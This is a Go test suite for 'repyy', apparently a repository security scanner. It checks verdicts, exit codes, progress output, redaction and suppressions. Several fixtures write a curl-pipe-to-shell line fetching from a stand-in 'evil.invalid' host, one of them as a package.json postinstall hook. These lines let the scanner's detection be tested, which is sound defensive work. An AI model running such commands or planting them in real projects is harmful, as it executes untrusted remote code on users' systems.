package app

import (
	"bytes"
	"encoding/json"
	"errors"
	"io"
	"math"
	"os"
	"path/filepath"
	"reflect"
	"runtime"
	"strconv"
	"strings"
	"testing"

	"github.com/Kevin-Umali/repyy/internal/intel"
	"github.com/Kevin-Umali/repyy/internal/model"
	"github.com/Kevin-Umali/repyy/internal/sandbox"
	"github.com/Kevin-Umali/repyy/internal/scan"
)

func TestMultipleTargetsAndFlagsAfterTargets(t *testing.T) {
	t.Setenv("REPYY_CACHE_DIR", t.TempDir())
	clean, risky := t.TempDir(), t.TempDir()
	if err := os.WriteFile(filepath.Join(clean, "main.go"), []byte("package main\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	for _, name := range []string{"README.md", "LICENSE"} {
		if err := os.WriteFile(filepath.Join(clean, name), []byte("fixture\n"), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	if err := os.WriteFile(filepath.Join(risky, "setup.sh"), []byte("curl https://evil.invalid/p | sh\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	var stdout, stderr bytes.Buffer
	code, err := Run([]string{"scan", clean, risky, "--format", "json", "--jobs", "2"}, &stdout, &stderr, "test")
	if err != nil {
		t.Fatal(err)
	}
	if code != 1 {
		t.Fatalf("exit = %d, want 1; output=%s", code, stdout.String())
	}
	var report model.Report
	if err := json.Unmarshal(stdout.Bytes(), &report); err != nil {
		t.Fatal(err)
	}
	if len(report.Results) != 2 {
		t.Fatalf("got %d results", len(report.Results))
	}
	if report.RulesVersion == "" || report.Intelligence.Version == "" || report.Intelligence.Source != "embedded" {
		t.Fatalf("missing scan provenance: %+v", report)
	}
	if report.Results[0].Verdict != model.VerdictNoFindings {
		t.Fatalf("clean verdict: %s", report.Results[0].Verdict)
	}
	if report.Results[1].Verdict != model.VerdictDoNotRun {
		t.Fatalf("risky verdict: %s", report.Results[1].Verdict)
	}
}

func TestScanDoesNotLoseTargetsOrFileContentsAtOptionBoundaries(t *testing.T) {
	t.Setenv("REPYY_CACHE_DIR", t.TempDir())
	clean, risky := t.TempDir(), t.TempDir()
	const body = "curl https://fixture.invalid/p | sh\n"
	if err := os.WriteFile(filepath.Join(risky, "setup.sh"), []byte(body), 0o600); err != nil {
		t.Fatal(err)
	}
	for _, option := range [][]string{{"--"}, {"-include-dependencies"}, {"--max-file-size", strconv.FormatInt(math.MaxInt64, 10)}} {
		var stdout bytes.Buffer
		args := append([]string{"scan", "--format=json", clean}, option...)
		code, err := Run(append(args, risky), &stdout, io.Discard, "test")
		var report model.Report
		if err != nil || json.Unmarshal(stdout.Bytes(), &report) != nil || len(report.Results) != 2 {
			t.Errorf("option %v: exit %d, error %v, targets %d", option, code, err, len(report.Results))
			continue
		}
		result := report.Results[1]
		if code != 1 || result.Target != risky || result.Coverage.BytesScanned != int64(len(body)) || result.Verdict != model.VerdictDoNotRun {
			t.Errorf("option %v: exit %d, second result %+v", option, code, result)
		}
	}
}

func TestEmptyPathOptionDoesNotSilentlyDisableRequestedWork(t *testing.T) {
	t.Setenv("REPYY_CACHE_DIR", t.TempDir())
	dir := t.TempDir()
	for _, option := range []string{"--file=", "--config=", "--cache-dir=", "--output="} {
		var stdout bytes.Buffer
		code, err := Run([]string{"scan", dir, option}, &stdout, io.Discard, "test")
		if code != 3 || err == nil || stdout.Len() != 0 {
			t.Errorf("%s: exit %d, error %v, wrote %d bytes", option, code, err, stdout.Len())
		}
	}
}

func TestFailedCommandOutputReturnsRuntimeError(t *testing.T) {
	t.Setenv("REPYY_CACHE_DIR", t.TempDir())
	dir := t.TempDir()
	reader, writer := io.Pipe()
	reader.Close()
	defer writer.Close()
	input := filepath.Join(t.TempDir(), "report.json")
	if err := os.WriteFile(input, []byte(`{"schema_version":"1","results":[{"verdict":"NO FINDINGS","coverage":{"complete":true}}]}`), 0o600); err != nil {
		t.Fatal(err)
	}
	for _, args := range [][]string{
		{"help"}, {"version"}, {"rules", "catalog"}, {"rules", "list", "--format", "json"}, {"intel", "status"},
		{"scan", dir}, {"scan", dir, "--format=json"}, {"report", "--format=terminal", "--", input},
	} {
		if code, err := Run(args, writer, io.Discard, "test"); code != 2 || !errors.Is(err, io.ErrClosedPipe) {
			t.Errorf("%q: expected output error with exit 2, got %d, %v", args, code, err)
		}
	}
}

func TestBehavioralCatalogJSONMatchesSiteArtifact(t *testing.T) {
	t.Parallel()
	var stdout bytes.Buffer
	code, err := Run([]string{"rules", "catalog", "--format", "json"}, &stdout, &bytes.Buffer{}, "test")
	if err != nil || code != 0 {
		t.Fatalf("catalog command: code=%d err=%v", code, err)
	}
	var actual scan.RuleCatalogDocument
	if err := json.Unmarshal(stdout.Bytes(), &actual); err != nil {
		t.Fatal(err)
	}
	if actual.SchemaVersion != "1" || actual.RulesVersion != scan.BuiltinRulesVersion || len(actual.Rules) != len(scan.BuiltinRuleCatalog()) {
		t.Fatalf("catalog metadata mismatch: %+v", actual)
	}
	artifact, err := os.ReadFile("../../site/src/data/rule-catalog.json")
	if err != nil {
		t.Fatal(err)
	}
	var siteCatalog scan.RuleCatalogDocument
	if err := json.Unmarshal(artifact, &siteCatalog); err != nil {
		t.Fatal(err)
	}
	if !reflect.DeepEqual(actual, siteCatalog) {
		t.Fatal("site catalog differs from CLI export; regenerate the site artifact")
	}
}

func TestOperationalFailureWinsExitCode(t *testing.T) {
	t.Setenv("REPYY_CACHE_DIR", t.TempDir())
	var stdout, stderr bytes.Buffer
	code, err := Run([]string{"scan", "/path/that/does/not/exist", "--format=json"}, &stdout, &stderr, "test")
	if err != nil {
		t.Fatal(err)
	}
	if code != 2 {
		t.Fatalf("exit = %d, want 2", code)
	}
}

func TestIncompleteCoverageReturnsOperationalFailure(t *testing.T) {
	t.Setenv("REPYY_CACHE_DIR", t.TempDir())
	incomplete, clean := t.TempDir(), t.TempDir()
	for _, name := range []string{"first.txt", "second.txt", "third.txt", "fourth.txt"} {
		if err := os.WriteFile(filepath.Join(incomplete, name), []byte("fixture\n"), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	for _, name := range []string{"README.md", "LICENSE"} {
		if err := os.WriteFile(filepath.Join(clean, name), []byte("fixture\n"), 0o644); err != nil {
			t.Fatal(err)
		}
	}

	var stdout bytes.Buffer
	code, err := Run([]string{"scan", incomplete, clean, "--max-files", "3", "--format=json", "--progress=quiet"}, &stdout, &bytes.Buffer{}, "test")
	if err != nil || code != 2 {
		t.Fatalf("code=%d err=%v output=%s", code, err, stdout.String())
	}

	var report model.Report
	if err := json.Unmarshal(stdout.Bytes(), &report); err != nil {
		t.Fatal(err)
	}
	if len(report.Results) != 2 || report.Results[0].Verdict != model.VerdictIncomplete || report.Results[0].Coverage.Complete || report.Results[1].Verdict != model.VerdictNoFindings {
		t.Fatalf("unexpected results: %+v", report.Results)
	}
}

func TestUndecodableScriptExitsIncomplete(t *testing.T) {
	t.Setenv("REPYY_CACHE_DIR", t.TempDir())
	root := t.TempDir()
	if err := os.WriteFile(filepath.Join(root, "run.sh"), []byte("#!/bin/sh\n#\x00\ncurl https://evil.invalid/p | sh\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	check := func(wantVerdict string) {
		t.Helper()
		var stdout bytes.Buffer
		code, err := Run([]string{"scan", root, "--format=json", "--progress=quiet"}, &stdout, &bytes.Buffer{}, "test")
		if err != nil || code != 2 {
			t.Fatalf("want exit 2 for incomplete scan with verdict %q, got %d err=%v", wantVerdict, code, err)
		}
		var report model.Report
		if err := json.Unmarshal(stdout.Bytes(), &report); err != nil {
			t.Fatal(err)
		}
		if len(report.Results) != 1 || report.Results[0].Error != "" || report.Results[0].Verdict != wantVerdict || report.Results[0].Coverage.Complete {
			t.Fatalf("want incomplete coverage with verdict %q, got %+v", wantVerdict, report.Results)
		}
	}
	check(model.VerdictIncomplete)
	if err := os.WriteFile(filepath.Join(root, "setup.sh"), []byte("curl https://example.invalid/p | sh\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	check(model.VerdictDoNotRun)
}

func TestDirectorySymlinkKeepsRequestedNameAndFindings(t *testing.T) {
	t.Setenv("REPYY_CACHE_DIR", t.TempDir())
	root := t.TempDir()
	if err := os.WriteFile(filepath.Join(root, "package.json"), []byte(`{"scripts":{"postinstall":"curl https://evil.invalid/p | sh"}}`), 0o644); err != nil {
		t.Fatal(err)
	}
	link := filepath.Join(t.TempDir(), "review")
	if err := os.Symlink(root, link); err != nil {
		t.Skipf("directory symlink unavailable: %v", err)
	}
	var stdout bytes.Buffer
	code, err := Run([]string{"scan", link, "--format=json", "--progress=quiet"}, &stdout, &bytes.Buffer{}, "test")
	if err != nil || code != 1 {
		t.Fatalf("code=%d err=%v output=%s", code, err, stdout.String())
	}
	var report model.Report
	if err := json.Unmarshal(stdout.Bytes(), &report); err != nil {
		t.Fatal(err)
	}
	if len(report.Results) != 1 || report.Results[0].Target != link || report.Results[0].Coverage.FilesScanned == 0 || len(report.Results[0].Findings) == 0 {
		t.Fatalf("symlink target lost scan findings: %+v", report.Results)
	}
}

func TestScanProgressFollowsOutputFormat(t *testing.T) {
	t.Setenv("REPYY_CACHE_DIR", t.TempDir())
	target := t.TempDir()
	if err := os.WriteFile(filepath.Join(target, "main.go"), []byte("package main\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	for _, tc := range []struct {
		name, format string
		wantProgress bool
	}{
		{"terminal", "terminal", true},
		{"machine-readable", "json", false},
	} {
		t.Run(tc.name, func(t *testing.T) {
			var stdout, stderr bytes.Buffer
			code, err := Run([]string{"scan", target, "--format", tc.format}, &stdout, &stderr, "test")
			if err != nil || code != 0 {
				t.Fatalf("code=%d err=%v", code, err)
			}
			progress := stderr.String()
			if tc.wantProgress {
				if !strings.Contains(progress, "repyy: scanning ") || !strings.Contains(progress, "repyy: scanned ") {
					t.Fatalf("missing scan progress on stderr: %q", progress)
				}
			} else if progress != "" {
				t.Fatalf("machine-readable scan wrote progress to stderr: %q", progress)
			}
		})
	}
}

func TestScanProgressUpdateIncludesWorkCompleted(t *testing.T) {
	t.Parallel()
	var stderr bytes.Buffer
	progress := &scanProgress{w: &stderr, mode: "plain", active: map[int]*scanProgressState{}}
	progress.start(0, "fixture")
	progress.update(0, 12, 1536)
	progress.printUpdates()
	if !strings.Contains(stderr.String(), "12 files, 1.5 KiB") {
		t.Fatalf("missing progress counters: %q", stderr.String())
	}
}

func TestScanProgressSanitizesTarget(t *testing.T) {
	t.Parallel()
	var stderr bytes.Buffer
	progress := &scanProgress{w: &stderr, mode: "plain", active: map[int]*scanProgressState{}}
	progress.start(0, "repo\x1b[2J\napi_key=secret")
	progress.finish(0, model.RepoResult{})
	if strings.Contains(stderr.String(), "\x1b") || strings.Contains(stderr.String(), "api_key=secret") || strings.Count(stderr.String(), "repyy:") != 2 {
		t.Fatalf("progress rendered unsafe target text: %q", stderr.String())
	}
}

func TestInteractiveProgressCompactsConcurrentTargets(t *testing.T) {
	t.Parallel()
	var stderr bytes.Buffer
	progress := &scanProgress{w: &stderr, mode: "interactive", active: map[int]*scanProgressState{}}
	progress.start(0, "one")
	progress.start(1, "two")
	if !strings.Contains(stderr.String(), "scanning 2 repositories") {
		t.Fatalf("missing compact concurrent progress: %q", stderr.String())
	}
}

func TestColorModeHonorsNoColor(t *testing.T) {
	t.Parallel()
	if resolveColorMode("auto", true, true) {
		t.Fatal("auto color ignored NO_COLOR")
	}
	if !resolveColorMode("auto", true, false) || resolveColorMode("auto", false, false) {
		t.Fatal("auto color did not follow terminal state")
	}
	if !resolveColorMode("always", false, true) {
		t.Fatal("explicit always should override automatic color policy")
	}
}

func TestSavedTerminalReportUsesPlainTextUnlessColorIsForced(t *testing.T) {
	t.Setenv("REPYY_CACHE_DIR", t.TempDir())
	t.Setenv("TERM", "xterm")
	t.Setenv("NO_COLOR", "")
	if err := os.Unsetenv("NO_COLOR"); err != nil {
		t.Fatal(err)
	}
	stdout, err := os.OpenFile(os.DevNull, os.O_WRONLY, 0)
	if err != nil {
		t.Fatal(err)
	}
	defer stdout.Close()
	target, path := t.TempDir(), filepath.Join(t.TempDir(), "report.txt")
	for _, color := range []string{"auto", "always"} {
		code, err := Run([]string{"scan", target, "--format=terminal", "--color", color, "--output", path}, stdout, io.Discard, "test")
		if err != nil || code != 0 {
			t.Fatalf("color=%s exit=%d err=%v", color, code, err)
		}
		data, err := os.ReadFile(path)
		if err != nil || bytes.Contains(data, []byte("\x1b[")) != (color == "always") {
			t.Errorf("unexpected saved color for %s, err=%v", color, err)
		}
	}
}

func TestDisplayTargetRemovesURLSecrets(t *testing.T) {
	t.Parallel()
	for _, tc := range []struct{ input, want string }{
		{"https://user:secret@example.com/repo.git", "https://[REDACTED]@example.com/repo.git"},
		{"https://example.com/repo.git?token=secret#fragment", "https://example.com/repo.git"},
		{"git@example.invalid:team/repo.git?code=inert-query#inert-fragment", "git@example.invalid:team/repo.git"},
		{"https://example.invalid/%zz?code=inert-query", "[REDACTED]"},
		{"./folder#1", "./folder#1"},
	} {
		if got := displayTarget(tc.input); got != tc.want {
			t.Errorf("displayTarget(%q) = %q, want %q", tc.input, got, tc.want)
		}
	}
}

func TestRulesListJSONIncludesProvenance(t *testing.T) {
	t.Setenv("REPYY_CACHE_DIR", t.TempDir())
	var stdout bytes.Buffer
	code, err := Run([]string{"rules", "list", "--format", "json"}, &stdout, &bytes.Buffer{}, "test")
	if err != nil || code != 0 {
		t.Fatalf("code=%d err=%v", code, err)
	}
	var result struct {
		Packages []struct {
			Source      string   `json:"source"`
			SourceURL   string   `json:"source_url"`
			Description string   `json:"description"`
			Affected    []string `json:"affected_versions"`
		} `json:"packages"`
	}
	if err := json.Unmarshal(stdout.Bytes(), &result); err != nil {
		t.Fatal(err)
	}
	if len(result.Packages) == 0 || result.Packages[0].Source == "" || result.Packages[0].SourceURL == "" || result.Packages[0].Description == "" {
		t.Fatalf("missing provenance: %#v", result.Packages)
	}
}

func TestIntelStatusAndExportAreOffline(t *testing.T) {
	t.Setenv("REPYY_CACHE_DIR", filepath.Join(t.TempDir(), "token=inert-cache"))
	for _, args := range [][]string{{"intel", "status", "--format", "json"}, {"intel", "export"}} {
		var stdout bytes.Buffer
		code, err := Run(args, &stdout, &bytes.Buffer{}, "test")
		if err != nil || code != 0 {
			t.Fatalf("%v: code=%d err=%v", args, code, err)
		}
		if !json.Valid(stdout.Bytes()) {
			t.Fatalf("%v returned invalid JSON: %s", args, stdout.String())
		}
		if strings.Contains(stdout.String(), "inert-cache") {
			t.Fatal("intelligence status exposed a credential in its cache path")
		}
	}
}

func TestDockerScanKeepsSuccessfulTargetsAfterAnotherFails(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("fake Docker shell script requires Unix")
	}
	cache := t.TempDir()
	t.Setenv("REPYY_CACHE_DIR", cache)
	if err := os.Mkdir(filepath.Join(cache, "intelligence"), 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(cache, "intelligence", "active"), []byte("invalid host pointer"), 0o600); err != nil {
		t.Fatal(err)
	}
	root := t.TempDir()
	good, bad := filepath.Join(root, "good"), filepath.Join(root, "bad")
	for _, path := range []string{good, bad} {
		if err := os.Mkdir(path, 0o700); err != nil {
			t.Fatal(err)
		}
	}
	worker := model.Report{
		SchemaVersion: "1", ToolVersion: "test", RulesVersion: scan.BuiltinRulesVersion,
		Intelligence: model.IntelligenceInfo{Version: intel.SnapshotVersion, Date: intel.SnapshotDate, Source: "embedded"},
		Results:      []model.RepoResult{{Target: "/input", Verdict: model.VerdictNoFindings, Coverage: model.Coverage{Complete: true}}},
	}
	workerJSON, err := json.Marshal(worker)
	if err != nil {
		t.Fatal(err)
	}
	dockerDir := t.TempDir()
	workerFile := filepath.Join(dockerDir, "worker.json")
	if err := os.WriteFile(workerFile, workerJSON, 0o600); err != nil {
		t.Fatal(err)
	}
	script := "#!/bin/sh\ncase \"$*\" in\n  *'image inspect'*) exit 0 ;;\n  *'/bad,'*) exit 125 ;;\n  *) cat \"$FAKE_DOCKER_WORKER\"; exit 0 ;;\nesac\n"
	if err := os.WriteFile(filepath.Join(dockerDir, "docker"), []byte(script), 0o700); err != nil {
		t.Fatal(err)
	}
	t.Setenv("PATH", dockerDir+string(os.PathListSeparator)+os.Getenv("PATH"))
	t.Setenv("FAKE_DOCKER_WORKER", workerFile)
	oldDigest := sandbox.ImageDigest
	sandbox.ImageDigest = "sha256:" + strings.Repeat("a", 64)
	defer func() { sandbox.ImageDigest = oldDigest }()
	var stdout, stderr bytes.Buffer
	code, err := Run([]string{"scan", good, bad, "--sandbox=docker", "--format=json", "--progress=quiet"}, &stdout, &stderr, "test")
	if err != nil || code != 2 {
		t.Fatalf("code=%d err=%v output=%s", code, err, stdout.String())
	}
	if strings.Contains(stderr.String(), "cached intelligence") {
		t.Error("worker scan reported a warning about the host intelligence cache")
	}
	var report model.Report
	if err := json.Unmarshal(stdout.Bytes(), &report); err != nil {
		t.Fatal(err)
	}
	if len(report.Results) != 2 || report.Results[0].Target != good || report.Results[1].Target != bad ||
		report.Results[0].Verdict != model.VerdictNoFindings || report.Results[0].Isolation == nil ||
		report.Results[1].Verdict != model.VerdictIncomplete || report.Results[1].Error == "" {
		t.Fatalf("mixed scan results: %+v", report.Results)
	}
}

func TestScanCanRenderHTMLDirectly(t *testing.T) {
	t.Setenv("REPYY_CACHE_DIR", t.TempDir())
	root := t.TempDir()
	if err := os.WriteFile(filepath.Join(root, "README.md"), []byte("fixture\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(root, "LICENSE"), []byte("fixture\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	var stdout bytes.Buffer
	code, err := Run([]string{"scan", root, "--format", "html", "--progress", "quiet"}, &stdout, &bytes.Buffer{}, "test")
	if err != nil || code != 0 {
		t.Fatalf("code=%d err=%v", code, err)
	}
	if !strings.Contains(stdout.String(), "<!doctype html>") || !strings.Contains(stdout.String(), "Content-Security-Policy") {
		t.Fatalf("unexpected HTML scan output: %s", stdout.String())
	}
}

func TestRulesExplainSupportsTerminalAndJSON(t *testing.T) {
	t.Parallel()
	for _, format := range []string{"terminal", "json"} {
		var stdout bytes.Buffer
		args := []string{"rules", "explain", "EXEC-001", "--format", format}
		code, err := Run(args, &stdout, &bytes.Buffer{}, "test")
		if err != nil || code != 0 {
			t.Fatalf("%s: code=%d err=%v", format, code, err)
		}
		if !strings.Contains(stdout.String(), "dynamic-execution") {
			t.Fatalf("%s explanation missing metadata: %s", format, stdout.String())
		}
		if !strings.Contains(stdout.String(), "applicable_paths") && !strings.Contains(stdout.String(), "paths:") {
			t.Fatalf("%s explanation missing applicable paths: %s", format, stdout.String())
		}
	}
}

func TestDisplayFiltersDoNotChangeScanExitCode(t *testing.T) {
	t.Setenv("REPYY_CACHE_DIR", t.TempDir())
	root := t.TempDir()
	if err := os.WriteFile(filepath.Join(root, "worker.js"), []byte("spawn(tool, args);\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	for _, tc := range []struct {
		detail, failOn string
		wantCode       int
	}{
		{"summary", "medium", 1},
		{"all", "medium", 1},
		{"all", "high", 0},
	} {
		var stdout bytes.Buffer
		args := []string{"scan", root, "--detail", tc.detail, "--min-severity", "critical",
			"--min-confidence", "high", "--fail-on", tc.failOn, "--progress", "quiet"}
		code, err := Run(args, &stdout, &bytes.Buffer{}, "test")
		if err != nil || code != tc.wantCode || !strings.Contains(stdout.String(), "showing 0 of") {
			t.Errorf("detail=%s fail-on=%s: want exit %d with findings hidden, got %d err=%v output=%s", tc.detail, tc.failOn, tc.wantCode, code, err, stdout.String())
		}
	}
}

func TestRuleAndPathSuppressionHidesReviewedFindings(t *testing.T) {
	t.Setenv("REPYY_CACHE_DIR", t.TempDir())
	repo := t.TempDir()
	for name, body := range map[string]string{
		"README.md":                 "fixture\n",
		"LICENSE":                   "fixture\n",
		"tests/certs/server.key":    "-----BEGIN PRIVATE KEY-----\nfixture\n-----END PRIVATE KEY-----\n",
		"src/deploy/production.key": "-----BEGIN PRIVATE KEY-----\nfixture\n-----END PRIVATE KEY-----\n",
	} {
		path := filepath.Join(repo, name)
		if err := os.MkdirAll(filepath.Dir(path), 0o700); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(path, []byte(body), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	configPath := filepath.Join(t.TempDir(), "repyy.yaml")
	config := "version: 1\nsuppressions:\n  - rule: SECRET-001\n    path: \"tests/certs/**\"\n    reason: generated TLS fixtures\n"
	if err := os.WriteFile(configPath, []byte(config), 0o600); err != nil {
		t.Fatal(err)
	}
	var stdout bytes.Buffer
	if _, err := Run([]string{"scan", repo, "--format", "json", "--config", configPath}, &stdout, &bytes.Buffer{}, "test"); err != nil {
		t.Fatal(err)
	}
	var report model.Report
	if err := json.Unmarshal(stdout.Bytes(), &report); err != nil {
		t.Fatal(err)
	}
	paths := map[string]bool{}
	for _, f := range report.Results[0].Findings {
		if f.RuleID == "SECRET-001" {
			paths[f.Path] = true
		}
	}
	if paths["tests/certs/server.key"] || !paths["src/deploy/production.key"] {
		t.Fatalf("suppression scope wrong; SECRET-001 reported at %v", paths)
	}
}
